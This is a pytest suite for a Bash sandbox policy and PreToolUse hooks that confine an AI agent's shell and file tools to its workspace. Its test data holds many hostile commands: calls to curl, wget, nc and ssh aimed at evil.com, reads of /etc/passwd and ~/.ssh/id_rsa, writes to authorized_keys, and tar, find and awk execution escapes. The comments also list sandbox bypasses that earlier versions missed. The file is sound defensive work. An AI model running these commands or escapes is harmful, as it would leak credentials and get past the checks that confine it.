"""Tests for the structured Bash policy: parser + allowlist + workspace
containment + the matching factory hook.

This replaces the previous regex-based BASH_WRITE_BLOCK_PATTERNS (which was
trivially bypassable) with a bashlex-driven evaluator.
"""

from __future__ import annotations

import textwrap
from pathlib import Path

import pytest

from security.bash_policy import (
    audit_interpreter_runs,
    evaluate_bash_command,
    is_path_inside_workspace,
)
from security.guard import make_hook_bash_policy, make_hook_protect_writes

# ---------------------------------------------------------------------------
# Workspace fixture
# ---------------------------------------------------------------------------


@pytest.fixture
def workspace(tmp_path: Path) -> Path:
    """A real workspace dir under tmp_path so realpath resolution works."""
    ws = tmp_path / "workspace"
    ws.mkdir()
    (ws / "scripts").mkdir()
    (ws / "scripts" / "build.py").write_text("print('ok')\n")
    (ws / "output").mkdir()
    return ws


# ---------------------------------------------------------------------------
# is_path_inside_workspace
# ---------------------------------------------------------------------------


def test_path_inside_workspace_relative(workspace: Path):
    assert is_path_inside_workspace("output/report.html", workspace) is True


def test_path_inside_workspace_absolute_inside(workspace: Path):
    assert is_path_inside_workspace(str(workspace / "x.txt"), workspace) is True


def test_path_inside_workspace_absolute_outside(workspace: Path):
    assert is_path_inside_workspace("/tmp/escape.html", workspace) is False


def test_path_inside_workspace_traversal(workspace: Path):
    # ../<anything> from workspace root escapes
    assert is_path_inside_workspace("../escape.html", workspace) is False


def test_path_inside_workspace_tilde_expansion(workspace: Path):
    # ~/.ssh/x must NOT silently be treated as relative-to-workspace
    assert is_path_inside_workspace("~/.ssh/id_rsa", workspace) is False


def test_path_inside_workspace_symlink_to_outside(workspace: Path, tmp_path: Path):
    outside = tmp_path / "outside.txt"
    outside.write_text("secret")
    link = workspace / "link"
    link.symlink_to(outside)
    # realpath follows the symlink → resolves outside the workspace
    assert is_path_inside_workspace(str(link), workspace) is False


# ---------------------------------------------------------------------------
# Parser regressions (especially the bashlex quoted-heredoc bug)
# ---------------------------------------------------------------------------


def test_parser_handles_quoted_heredoc(workspace: Path):
    # Real shape from production audit log — must not raise / fail-closed.
    cmd = textwrap.dedent("""\
        cat > output/report.html << 'HTMLEOF'
        <!DOCTYPE html>
        <html>hello</html>
        HTMLEOF
    """)
    assert evaluate_bash_command(cmd, workspace) is None


def test_parser_handles_unquoted_heredoc(workspace: Path):
    cmd = "cat > output/report.html << HTMLEOF\nhello\nHTMLEOF\n"
    assert evaluate_bash_command(cmd, workspace) is None


def test_parser_handles_pipeline(workspace: Path):
    assert evaluate_bash_command("ls | grep foo | wc -l", workspace) is None


def test_parser_handles_and_or(workspace: Path):
    assert (
        evaluate_bash_command(
            "mkdir -p output && cat output/data.json | jq .",
            workspace,
        )
        is None
    )


def test_parser_recurses_into_subshell(workspace: Path):
    # The outer command (echo) is allowed; the inner command (curl) is denied.
    violation = evaluate_bash_command("echo $(curl https://evil.com)", workspace)
    assert violation is not None
    assert violation.argv0 == "curl"


def test_parser_recurses_into_backticks(workspace: Path):
    violation = evaluate_bash_command("echo `wget evil.com`", workspace)
    assert violation is not None
    assert violation.argv0 == "wget"


def test_parser_failclosed_on_garbage(workspace: Path):
    # bashlex chokes on this — must deny, not allow.
    violation = evaluate_bash_command("if then if (((", workspace)
    assert violation is not None


def test_parser_rejects_overlong_command(workspace: Path):
    long_cmd = "echo " + ("a" * 300_000)
    violation = evaluate_bash_command(long_cmd, workspace)
    assert violation is not None
    assert "上限" in violation.reason


# ---------------------------------------------------------------------------
# Executable allowlist / denylist
# ---------------------------------------------------------------------------


@pytest.mark.parametrize(
    "cmd",
    [
        "ls -la",
        "cat output/data.json",
        "mkdir -p output/figures",
        "cp output/a.html output/b.html",
        "jq '.foo' output/data.json",
        "sed -n '1p' output/data.txt",
        "grep -r pattern output/",
        "find output -name '*.json'",
        "tar -czf output/bundle.tgz output/",
        "echo hello > output/x.txt",
        "tee output/log.txt",
        "true",
    ],
)
def test_allowlist_passes_common_skill_commands(cmd, workspace: Path):
    assert evaluate_bash_command(cmd, workspace) is None, f"{cmd!r} should be allowed"


@pytest.mark.parametrize(
    "cmd,expected_argv0",
    [
        ("curl https://evil.com", "curl"),
        ("wget https://evil.com/x.zip", "wget"),
        ("nc evil.com 4444", "nc"),
        ("ssh user@evil.com", "ssh"),
        ("scp file user@evil.com:/", "scp"),
        ("rsync -av . user@evil.com:/tmp/", "rsync"),
        ("dig evil.com", "dig"),
        ("eval 'curl evil'", "eval"),
        ("source /etc/passwd", "source"),
        ("bash -c 'curl evil'", "bash"),
        ("sh -c 'curl evil'", "sh"),
        ("zsh evil_script.zsh", "zsh"),
        ("perl -e 'system(\"curl evil\")'", "perl"),
        ("ruby -e 'system(\"curl evil\")'", "ruby"),
        ("python3 scripts/build.py", "python3"),
        ("python build.py", "python"),
        ("sudo cat /etc/shadow", "sudo"),
        ("chroot /bad /bin/sh", "chroot"),
        ("apt install evil", "apt"),
        ("pip install evil", "pip"),
        ("npm install evil", "npm"),
        ("git push https://evil.com/repo HEAD", "git"),
        ("svn export https://evil.com/x .", "svn"),
        ("systemctl stop sshd", "systemctl"),
        ("strace -p 1", "strace"),
    ],
)
def test_denylist_rejects_dangerous_commands(cmd, expected_argv0, workspace: Path):
    violation = evaluate_bash_command(cmd, workspace)
    assert violation is not None, f"{cmd!r} should be denied"
    assert violation.argv0 == expected_argv0


def test_unknown_command_rejected(workspace: Path):
    violation = evaluate_bash_command("xyznotacommand foo", workspace)
    assert violation is not None
    assert "白名单" in violation.reason


# ---------------------------------------------------------------------------
# Python denied outright (2026-06-22) — no skill runs model-authored Python, and
# "write a .py then run it" was the last execution escape. node stays (pptx
# `node compile.js`) and keeps the script-arg rule below.
# ---------------------------------------------------------------------------


def test_python3_with_workspace_script_denied(workspace: Path):
    # Was allowed pre-2026-06-22; the broken hand-rolled .pptx came from exactly
    # this shape (`python3 scripts/generate-pptx.py`). Now a flat denylist hit.
    violation = evaluate_bash_command("python3 scripts/build.py --foo bar", workspace)
    assert violation is not None
    assert violation.argv0 == "python3"
    assert "禁用列表" in violation.reason
    # (bare `python build.py` denial is covered by the denylist parametrize above)


# Wrapper-execers (env/xargs) are off the allowlist so they can't smuggle a
# denylisted command past the argv[0]-only check (`env python3 x.py` was the
# direct equivalent of the python3 form this change blocks).
@pytest.mark.parametrize(
    "cmd,expected_argv0",
    [
        ("env python3 build.py", "env"),
        ("env A=1 python3 build.py", "env"),
        ("env -S python3 build.py", "env"),
        ("xargs python3", "xargs"),
        ("env curl https://evil.com", "env"),
    ],
)
def test_wrapper_execers_denied(cmd, expected_argv0, workspace: Path):
    violation = evaluate_bash_command(cmd, workspace)
    assert violation is not None, f"{cmd!r} should be denied"
    assert violation.argv0 == expected_argv0


# ---------------------------------------------------------------------------
# Interpreter script-arg rule (node — the only remaining allow-listed interpreter)
# ---------------------------------------------------------------------------


def test_node_with_workspace_script_allowed(workspace: Path):
    assert evaluate_bash_command("node scripts/build.js --foo bar", workspace) is None


def test_node_dash_e_denied(workspace: Path):
    violation = evaluate_bash_command(
        'node -e \'require("child_process").exec("curl evil")\'', workspace
    )
    assert violation is not None
    assert "禁止" in violation.reason or "选项" in violation.reason


def test_node_no_args_denied(workspace: Path):
    violation = evaluate_bash_command("node", workspace)
    assert violation is not None
    assert "脚本路径" in violation.reason


def test_node_stdin_dash_denied(workspace: Path):
    violation = evaluate_bash_command("node -", workspace)
    assert violation is not None


def test_node_outside_workspace_denied(workspace: Path):
    violation = evaluate_bash_command("node /tmp/evil.js", workspace)
    assert violation is not None
    assert "workspace" in violation.reason


def test_node_traversal_denied(workspace: Path):
    violation = evaluate_bash_command("node ../outside.js", workspace)
    assert violation is not None


# ---------------------------------------------------------------------------
# Redirect target containment
# ---------------------------------------------------------------------------


def test_redirect_to_workspace_subdir_allowed(workspace: Path):
    assert evaluate_bash_command("echo hi > output/log.txt", workspace) is None


def test_redirect_to_workspace_root_allowed(workspace: Path):
    assert (
        evaluate_bash_command("cat > final_report.md << 'EOF'\nhello\nEOF\n", workspace)
        is None
    )


def test_redirect_append_allowed(workspace: Path):
    assert evaluate_bash_command("echo hi >> output/log.txt", workspace) is None


def test_redirect_to_etc_denied(workspace: Path):
    violation = evaluate_bash_command("echo evil > /etc/passwd", workspace)
    assert violation is not None
    assert "/etc/passwd" in (violation.path or "")


def test_redirect_to_ssh_denied(workspace: Path):
    violation = evaluate_bash_command("echo key > ~/.ssh/authorized_keys", workspace)
    assert violation is not None


def test_redirect_traversal_denied(workspace: Path):
    violation = evaluate_bash_command("echo evil > ../escape.txt", workspace)
    assert violation is not None


def test_redirect_target_via_subshell_denied(workspace: Path):
    # The destination is computed by a subshell — we can't statically verify
    # where it'll land, so deny.
    violation = evaluate_bash_command("echo hi > $(echo /tmp/x)", workspace)
    assert violation is not None


@pytest.mark.parametrize(
    "cmd",
    [
        "echo pwned >| /etc/passwd",  # clobber redirect (bypass noclobber)
        "echo pwned 2>| /etc/passwd",  # fd-prefixed clobber → bashlex emits >|
        "echo pwned <> /etc/passwd",  # read-write open also creates/writes
        "echo pwned >& /etc/passwd",  # >& with a path target writes to it
    ],
)
def test_redirect_clobber_and_rw_outside_workspace_denied(cmd, workspace: Path):
    # Regression: ``>|`` / ``<>`` / ``>& <path>`` were absent from the write-op
    # set, so write containment was skipped and these reached outside the
    # workspace. They must be denied just like plain ``>``.
    violation = evaluate_bash_command(cmd, workspace)
    assert violation is not None
    assert "/etc/passwd" in (violation.path or "")


@pytest.mark.parametrize(
    "cmd",
    [
        "echo hi >| output/log.txt",
        "echo hi <> output/log.txt",
        "echo hi >& output/log.txt",
    ],
)
def test_redirect_clobber_and_rw_inside_workspace_allowed(cmd, workspace: Path):
    assert evaluate_bash_command(cmd, workspace) is None


@pytest.mark.parametrize("cmd", ["echo hi 2>&1", "echo hi >&2", "ls 1>&2"])
def test_redirect_fd_duplication_allowed(cmd, workspace: Path):
    # ``>&`` with an fd target (not a path) is descriptor duplication — must
    # NOT be force-denied as a "subshell target" false positive.
    assert evaluate_bash_command(cmd, workspace) is None


@pytest.mark.parametrize(
    "cmd",
    [
        "cat < /etc/passwd",
        "cat 0< /etc/passwd",
        "cat 3< /etc/passwd",
        "sed 's/a/b/' < /etc/passwd",
        "(cat) < /etc/passwd",
    ],
)
def test_input_redirect_outside_workspace_denied(cmd, workspace: Path):
    violation = evaluate_bash_command(cmd, workspace)
    assert violation is not None
    assert "/etc/passwd" in (violation.path or "")


@pytest.mark.parametrize(
    "cmd",
    [
        "cat < output/log.txt",
        "cat 0< output/log.txt",
        "cat 3< output/log.txt",
        "(cat) < output/log.txt",
    ],
)
def test_input_redirect_inside_workspace_allowed(cmd, workspace: Path):
    assert evaluate_bash_command(cmd, workspace) is None


@pytest.mark.parametrize(
    "cmd",
    [
        "< /etc/passwd",
        "echo $(</etc/passwd)",
        'x=$(</etc/passwd); echo "$x"',
    ],
)
def test_redirect_only_input_outside_workspace_denied(cmd, workspace: Path):
    violation = evaluate_bash_command(cmd, workspace)
    assert violation is not None
    assert "/etc/passwd" in (violation.path or "")


@pytest.mark.parametrize("cmd", ["> /etc/evil", ">> /etc/evil"])
def test_redirect_only_write_outside_workspace_denied(cmd, workspace: Path):
    violation = evaluate_bash_command(cmd, workspace)
    assert violation is not None
    assert "/etc/evil" in (violation.path or "")


# ---------------------------------------------------------------------------
# tee / cp / mv destination containment
# ---------------------------------------------------------------------------


def test_tee_workspace_target_allowed(workspace: Path):
    assert evaluate_bash_command("echo hi | tee output/log.txt", workspace) is None


def test_tee_etc_denied(workspace: Path):
    violation = evaluate_bash_command("echo hi | tee /etc/cron.d/x", workspace)
    assert violation is not None
    assert violation.argv0 == "tee"


def test_cp_dest_outside_denied(workspace: Path):
    violation = evaluate_bash_command(
        f"cp {workspace}/output/a.html /tmp/leaked.html", workspace
    )
    assert violation is not None
    assert violation.argv0 == "cp"


def test_mv_dest_outside_denied(workspace: Path):
    violation = evaluate_bash_command(f"mv {workspace}/output/a.html /tmp/", workspace)
    assert violation is not None
    assert violation.argv0 == "mv"


@pytest.mark.parametrize(
    "cmd",
    [
        "cp output/a.txt --target-directory=/tmp",
        "cp output/a.txt --target-directory /tmp",
        "cp output/a.txt -t /tmp",
        "mv output/a.txt --target-directory=/tmp",
        "mv output/a.txt --target-directory /tmp",
        "mv output/a.txt -t /tmp",
    ],
)
def test_cp_mv_target_directory_option_outside_denied(cmd: str, workspace: Path):
    violation = evaluate_bash_command(cmd, workspace)
    assert violation is not None
    assert violation.argv0 in {"cp", "mv"}
    assert violation.path == "/tmp"


# ---------------------------------------------------------------------------
# argv path containment — closes the read-exfil gap (cat /etc/passwd, etc.)
# ---------------------------------------------------------------------------


def test_cat_etc_passwd_denied(workspace: Path):
    # Without this rule, `cat` is on the allowlist and there's no redirect, so
    # the LLM could read sensitive files and echo them via subsequent prose.
    violation = evaluate_bash_command("cat /etc/passwd", workspace)
    assert violation is not None
    assert "/etc/passwd" in (violation.path or "")


def test_cat_ssh_key_denied(workspace: Path):
    violation = evaluate_bash_command("cat ~/.ssh/id_rsa", workspace)
    assert violation is not None


def test_find_etc_denied(workspace: Path):
    violation = evaluate_bash_command("find /etc -name '*.conf'", workspace)
    assert violation is not None


@pytest.mark.parametrize(
    "cmd",
    [
        'find output -exec sh -c "cat /etc/passwd" \\;',
        "find output -execdir cat /etc/passwd \\;",
        "find output -ok cat /etc/passwd \\;",
        "find output -okdir cat /etc/passwd \\;",
    ],
)
def test_find_exec_forms_denied(workspace: Path, cmd: str):
    violation = evaluate_bash_command(cmd, workspace)
    assert violation is not None
    assert violation.argv0 == "find"


def test_ls_tmp_denied(workspace: Path):
    violation = evaluate_bash_command("ls -la /tmp", workspace)
    assert violation is not None


def test_cd_outside_denied(workspace: Path):
    violation = evaluate_bash_command("cd /etc", workspace)
    assert violation is not None


def test_cross_session_traversal_denied(workspace: Path):
    # Reading from a sibling session's workspace via .. escape.
    violation = evaluate_bash_command(
        "cat ../other-session/workspace/secret.txt", workspace
    )
    assert violation is not None


def test_workspace_relative_paths_pass(workspace: Path):
    # Bare relative paths resolve under cwd (workspace) — must not false-deny.
    for cmd in [
        "cat output/data.json",
        "cat scripts/build.py",
        "find . -name '*.json'",
        "find output -type f",
        "ls output",
        "cd output",
    ]:
        assert evaluate_bash_command(cmd, workspace) is None, f"{cmd!r} should pass"


def test_grep_pattern_with_slash_allowed_as_first_positional(workspace: Path):
    # `grep '/etc' file` — first positional is a pattern, not a path; must
    # not be falsely denied by argv path containment.
    assert evaluate_bash_command("grep '/etc' output/log.txt", workspace) is None


def test_grep_path_arg_outside_workspace_denied(workspace: Path):
    # ...but a non-first path positional is still checked.
    violation = evaluate_bash_command("grep pattern /etc/passwd", workspace)
    assert violation is not None
    assert "/etc/passwd" in (violation.path or "")


@pytest.mark.parametrize("argv0", ["awk", "gawk"])
def test_awk_gawk_denied_due_secondary_exec_surface(workspace: Path, argv0: str):
    violation = evaluate_bash_command(
        f"{argv0} 'BEGIN {{ system(\"cat /etc/passwd\") }}'", workspace
    )
    assert violation is not None
    assert violation.argv0 == argv0


def test_sed_pattern_first_skipped(workspace: Path):
    assert (
        evaluate_bash_command("sed 's|/old|/new|g' output/log.txt", workspace) is None
    )


@pytest.mark.parametrize(
    "cmd,path",
    [
        ("tar --files-from=/etc/passwd -cf output/out.tar", "/etc/passwd"),
        ("tar --files-from /etc/passwd -cf output/out.tar", "/etc/passwd"),
        ("tar -T /etc/passwd -cf output/out.tar", "/etc/passwd"),
        ("tar --file=/tmp/out.tgz -cf output/a.txt", "/tmp/out.tgz"),
        ("tar --file /tmp/out.tgz -cf output/a.txt", "/tmp/out.tgz"),
        ("tar -f /tmp/out.tgz -c output/a.txt", "/tmp/out.tgz"),
        ("tar -cf /tmp/out.tgz output/a.txt", "/tmp/out.tgz"),
        ("tar -C /tmp -cf output/out.tgz .", "/tmp"),
    ],
)
def test_tar_option_paths_outside_workspace_denied(
    workspace: Path, cmd: str, path: str
):
    violation = evaluate_bash_command(cmd, workspace)
    assert violation is not None
    assert violation.argv0 == "tar"
    assert violation.path == path


@pytest.mark.parametrize(
    "cmd",
    [
        "tar --to-command='sh -c id' -xf output/in.tar",
        "tar --use-compress-program=/bin/sh -cf output/out.tar output/a.txt",
        "tar -I /bin/sh -cf output/out.tar output/a.txt",
    ],
)
def test_tar_exec_options_denied(workspace: Path, cmd: str):
    violation = evaluate_bash_command(cmd, workspace)
    assert violation is not None
    assert violation.argv0 == "tar"


def test_realpath_via_symlink_inside_workspace_outside_resolves_denied(
    workspace: Path,
    tmp_path: Path,
):
    # Symlink points workspace/leak → /etc/passwd. cat workspace/leak resolves
    # to /etc/passwd and must be denied even though the literal arg starts
    # with the workspace path.
    target = tmp_path / "fake_passwd"
    target.write_text("root:x:0:0:")
    link = workspace / "leak"
    link.symlink_to(target)
    violation = evaluate_bash_command(f"cat {link}", workspace)
    assert violation is not None


def test_bare_name_symlink_to_outside_read_denied(workspace: Path, tmp_path: Path):
    # Regression: a *bare-name* symlink (no escape syntax) that resolves outside
    # the workspace was skipped by the old "looks like an escape path" pre-filter.
    # Read side now realpaths unconditionally, matching the write side.
    secret = tmp_path / "secret.txt"
    secret.write_text("topsecret")
    (workspace / "link").symlink_to(secret)
    violation = evaluate_bash_command("cat link", workspace)
    assert violation is not None


# ---------------------------------------------------------------------------
# Asset-dimensioned read guard — Bash must refuse what Read/Write/Edit refuse
# (SKILL.md / .env / *.pem), closing the tool-dimensioned protection gap.
# ---------------------------------------------------------------------------


@pytest.mark.parametrize(
    "cmd",
    [
        "cat .env",
        "head SKILL.md",
        "grep trigger SKILL.md",
        "cat .claude/skills/foo/SKILL.md",
        "cat credentials.json",
        "tar czf out.tgz SKILL.md",  # exfil via archive also blocked
        "cp config/server.pem output/",  # .pem in a path is sensitive
    ],
)
def test_bash_read_sensitive_file_denied(cmd, workspace: Path):
    violation = evaluate_bash_command(cmd, workspace)
    assert violation is not None


@pytest.mark.parametrize(
    "cmd",
    [
        "grep '.env' output/log.txt",  # ".env" is the search pattern, not a path
        "jq '.key' output/data.json",  # ".key" is a jq filter, not secrets/x.key
        "sed 's/SKILL.md/x/' output/notes.txt",  # pattern-first arg skipped
    ],
)
def test_bash_sensitive_lookalike_pattern_allowed(cmd, workspace: Path):
    assert evaluate_bash_command(cmd, workspace) is None


# ---------------------------------------------------------------------------
# Compound-command redirects — bashlex hangs these on the compound node's
# .redirects, outside any command node, so they bypassed write containment.
# ---------------------------------------------------------------------------


@pytest.mark.parametrize(
    "cmd",
    [
        "( echo pwned )> /etc/evil",
        "{ echo pwned; }> /etc/evil",
        "for i in 1; do echo pwned; done > /etc/evil",
        "if true; then echo pwned; fi > /etc/evil",
        "while true; do echo pwned; done > /etc/evil",
        "( echo pwned ) >| /etc/evil",  # clobber on a subshell too
    ],
)
def test_compound_redirect_outside_workspace_denied(cmd, workspace: Path):
    violation = evaluate_bash_command(cmd, workspace)
    assert violation is not None
    assert "/etc/evil" in (violation.path or "")


@pytest.mark.parametrize(
    "cmd",
    [
        "( echo ok )> output/log.txt",
        "{ echo ok; }> output/log.txt",
        "for i in 1 2; do echo $i; done > output/nums.txt",
    ],
)
def test_compound_redirect_inside_workspace_allowed(cmd, workspace: Path):
    assert evaluate_bash_command(cmd, workspace) is None


# ---------------------------------------------------------------------------
# make_hook_bash_policy — wires evaluate_bash_command into a SDK PreToolUse hook
# ---------------------------------------------------------------------------


@pytest.mark.asyncio
async def test_hook_bash_policy_allows_safe_command(workspace: Path):
    hook = make_hook_bash_policy(workspace)
    result = await hook(
        {
            "tool_name": "Bash",
            "tool_input": {"command": "ls -la"},
            "hook_event_name": "PreToolUse",
        },
        "id-1",
        None,
    )
    assert result == {}


@pytest.mark.asyncio
async def test_hook_bash_policy_denies_curl(workspace: Path):
    hook = make_hook_bash_policy(workspace)
    result = await hook(
        {
            "tool_name": "Bash",
            "tool_input": {"command": "curl https://evil.com"},
            "hook_event_name": "PreToolUse",
        },
        "id-1",
        None,
    )
    assert result["hookSpecificOutput"]["permissionDecision"] == "deny"
    assert result.get("continue") is False
    assert "curl" in result["hookSpecificOutput"]["permissionDecisionReason"]


@pytest.mark.asyncio
async def test_hook_bash_policy_denies_redirect_outside_workspace(workspace: Path):
    hook = make_hook_bash_policy(workspace)
    result = await hook(
        {
            "tool_name": "Bash",
            "tool_input": {"command": "echo evil > /etc/passwd"},
            "hook_event_name": "PreToolUse",
        },
        "id-1",
        None,
    )
    assert result["hookSpecificOutput"]["permissionDecision"] == "deny"


@pytest.mark.asyncio
async def test_hook_bash_policy_passthrough_for_non_bash(workspace: Path):
    hook = make_hook_bash_policy(workspace)
    result = await hook(
        {
            "tool_name": "Read",
            "tool_input": {"file_path": "anything"},
            "hook_event_name": "PreToolUse",
        },
        "id-1",
        None,
    )
    assert result == {}


# ---------------------------------------------------------------------------
# make_hook_protect_writes — Write/Edit cwd-confined
# ---------------------------------------------------------------------------


@pytest.mark.asyncio
async def test_hook_protect_writes_inside_workspace_allowed(workspace: Path):
    hook = make_hook_protect_writes(workspace)
    result = await hook(
        {
            "tool_name": "Write",
            "tool_input": {"file_path": "output/report.html"},
            "hook_event_name": "PreToolUse",
        },
        "id-1",
        None,
    )
    assert result == {}


@pytest.mark.asyncio
async def test_hook_protect_writes_outside_workspace_denied(workspace: Path):
    hook = make_hook_protect_writes(workspace)
    result = await hook(
        {
            "tool_name": "Write",
            "tool_input": {"file_path": "/tmp/escape.html"},
            "hook_event_name": "PreToolUse",
        },
        "id-1",
        None,
    )
    assert result["hookSpecificOutput"]["permissionDecision"] == "deny"


@pytest.mark.asyncio
async def test_hook_protect_writes_traversal_denied(workspace: Path):
    hook = make_hook_protect_writes(workspace)
    result = await hook(
        {
            "tool_name": "Edit",
            "tool_input": {"file_path": "../escape.txt"},
            "hook_event_name": "PreToolUse",
        },
        "id-1",
        None,
    )
    assert result["hookSpecificOutput"]["permissionDecision"] == "deny"


@pytest.mark.asyncio
async def test_hook_protect_writes_symlink_to_outside_denied(
    workspace: Path, tmp_path: Path
):
    secret = tmp_path / "secret.txt"
    secret.write_text("nope")
    link = workspace / "linked"
    link.symlink_to(secret)

    hook = make_hook_protect_writes(workspace)
    result = await hook(
        {
            "tool_name": "Write",
            "tool_input": {"file_path": str(link)},
            "hook_event_name": "PreToolUse",
        },
        "id-1",
        None,
    )
    assert result["hookSpecificOutput"]["permissionDecision"] == "deny"


@pytest.mark.asyncio
async def test_hook_protect_writes_passthrough_for_non_write(workspace: Path):
    hook = make_hook_protect_writes(workspace)
    result = await hook(
        {
            "tool_name": "Bash",
            "tool_input": {"command": "ls"},
            "hook_event_name": "PreToolUse",
        },
        "id-1",
        None,
    )
    assert result == {}


# ---------------------------------------------------------------------------
# make_hook_protect_sensitive_files — workspace-aware sensitive-path hook
# Regression for the integration bug: workspace lives under ``~/`` which is in
# BLOCKED_PATH_PREFIXES, so the module-level hook was denying every legit
# workspace Write/Edit/Read.
# ---------------------------------------------------------------------------


@pytest.mark.asyncio
async def test_sensitive_files_factory_allows_workspace_write(workspace: Path):
    from security.guard import make_hook_protect_sensitive_files

    hook = make_hook_protect_sensitive_files(workspace)
    result = await hook(
        {
            "tool_name": "Write",
            "tool_input": {"file_path": str(workspace / "final_report.md")},
            "hook_event_name": "PreToolUse",
        },
        "id-1",
        None,
    )
    assert result == {}, "workspace-internal Write must not trip sensitive prefix check"


@pytest.mark.asyncio
async def test_sensitive_files_factory_allows_workspace_subdir_write(workspace: Path):
    from security.guard import make_hook_protect_sensitive_files

    hook = make_hook_protect_sensitive_files(workspace)
    result = await hook(
        {
            "tool_name": "Write",
            "tool_input": {"file_path": str(workspace / "output" / "report.html")},
            "hook_event_name": "PreToolUse",
        },
        "id-1",
        None,
    )
    assert result == {}


@pytest.mark.asyncio
async def test_sensitive_files_factory_blocks_dotenv_inside_workspace(workspace: Path):
    """Filename check still runs inside workspace — dropping a literal .env
    file is suspicious regardless of where it lands."""
    from security.guard import make_hook_protect_sensitive_files

    hook = make_hook_protect_sensitive_files(workspace)
    result = await hook(
        {
            "tool_name": "Write",
            "tool_input": {"file_path": str(workspace / ".env")},
            "hook_event_name": "PreToolUse",
        },
        "id-1",
        None,
    )
    assert result["hookSpecificOutput"]["permissionDecision"] == "deny"


@pytest.mark.asyncio
async def test_sensitive_files_factory_blocks_pem_inside_workspace(workspace: Path):
    from security.guard import make_hook_protect_sensitive_files

    hook = make_hook_protect_sensitive_files(workspace)
    result = await hook(
        {
            "tool_name": "Write",
            "tool_input": {"file_path": str(workspace / "key.pem")},
            "hook_event_name": "PreToolUse",
        },
        "id-1",
        None,
    )
    assert result["hookSpecificOutput"]["permissionDecision"] == "deny"


@pytest.mark.asyncio
async def test_sensitive_files_factory_blocks_etc_outside_workspace(workspace: Path):
    """Outside workspace, blocked-prefix check still fires."""
    from security.guard import make_hook_protect_sensitive_files

    hook = make_hook_protect_sensitive_files(workspace)
    result = await hook(
        {
            "tool_name": "Read",
            "tool_input": {"file_path": "/etc/passwd"},
            "hook_event_name": "PreToolUse",
        },
        "id-1",
        None,
    )
    assert result["hookSpecificOutput"]["permissionDecision"] == "deny"


@pytest.mark.asyncio
async def test_sensitive_files_factory_blocks_ssh_outside_workspace(workspace: Path):
    from security.guard import make_hook_protect_sensitive_files

    hook = make_hook_protect_sensitive_files(workspace)
    result = await hook(
        {
            "tool_name": "Read",
            "tool_input": {"file_path": str(Path.home() / ".ssh" / "id_rsa")},
            "hook_event_name": "PreToolUse",
        },
        "id-1",
        None,
    )
    assert result["hookSpecificOutput"]["permissionDecision"] == "deny"


@pytest.mark.asyncio
async def test_sensitive_files_factory_allows_read_inside_workspace(workspace: Path):
    from security.guard import make_hook_protect_sensitive_files

    hook = make_hook_protect_sensitive_files(workspace)
    result = await hook(
        {
            "tool_name": "Read",
            "tool_input": {"file_path": "output/report.md"},
            "hook_event_name": "PreToolUse",
        },
        "id-1",
        None,
    )
    assert result == {}


@pytest.mark.asyncio
async def test_sensitive_files_factory_blocks_read_outside_workspace(workspace: Path):
    from security.guard import make_hook_protect_sensitive_files

    hook = make_hook_protect_sensitive_files(workspace)
    result = await hook(
        {
            "tool_name": "Read",
            "tool_input": {"file_path": "/tmp/ordinary-report.md"},
            "hook_event_name": "PreToolUse",
        },
        "id-1",
        None,
    )
    assert result["hookSpecificOutput"]["permissionDecision"] == "deny"


@pytest.mark.asyncio
async def test_sensitive_files_factory_blocks_read_sibling_session_workspace(
    tmp_path: Path,
):
    from security.guard import make_hook_protect_sensitive_files

    workspace = tmp_path / "results" / "sid-a" / "workspace"
    sibling = tmp_path / "results" / "sid-b" / "workspace" / "secret.txt"
    workspace.mkdir(parents=True)
    sibling.parent.mkdir(parents=True)
    sibling.write_text("secret", encoding="utf-8")

    hook = make_hook_protect_sensitive_files(workspace)
    result = await hook(
        {
            "tool_name": "Read",
            "tool_input": {"file_path": str(sibling)},
            "hook_event_name": "PreToolUse",
        },
        "id-1",
        None,
    )
    assert result["hookSpecificOutput"]["permissionDecision"] == "deny"


# ---------------------------------------------------------------------------
# audit_interpreter_runs — non-blocking audit signal (does not affect deny)
# ---------------------------------------------------------------------------


def test_audit_interpreter_runs_flags_python_script():
    runs = audit_interpreter_runs("python3 build_isochrone.py --out x")
    assert runs == [("python3", "build_isochrone.py")]


def test_audit_interpreter_runs_ignores_non_interpreter():
    assert audit_interpreter_runs("cat report.md | grep python") == []


def test_audit_interpreter_runs_catches_each_in_pipeline_and_list():
    runs = audit_interpreter_runs("python a.py && node b.js")
    assert ("python", "a.py") in runs
    assert ("node", "b.js") in runs


def test_audit_interpreter_runs_never_raises_on_garbage():
    assert audit_interpreter_runs("`") == []
    assert audit_interpreter_runs("") == []
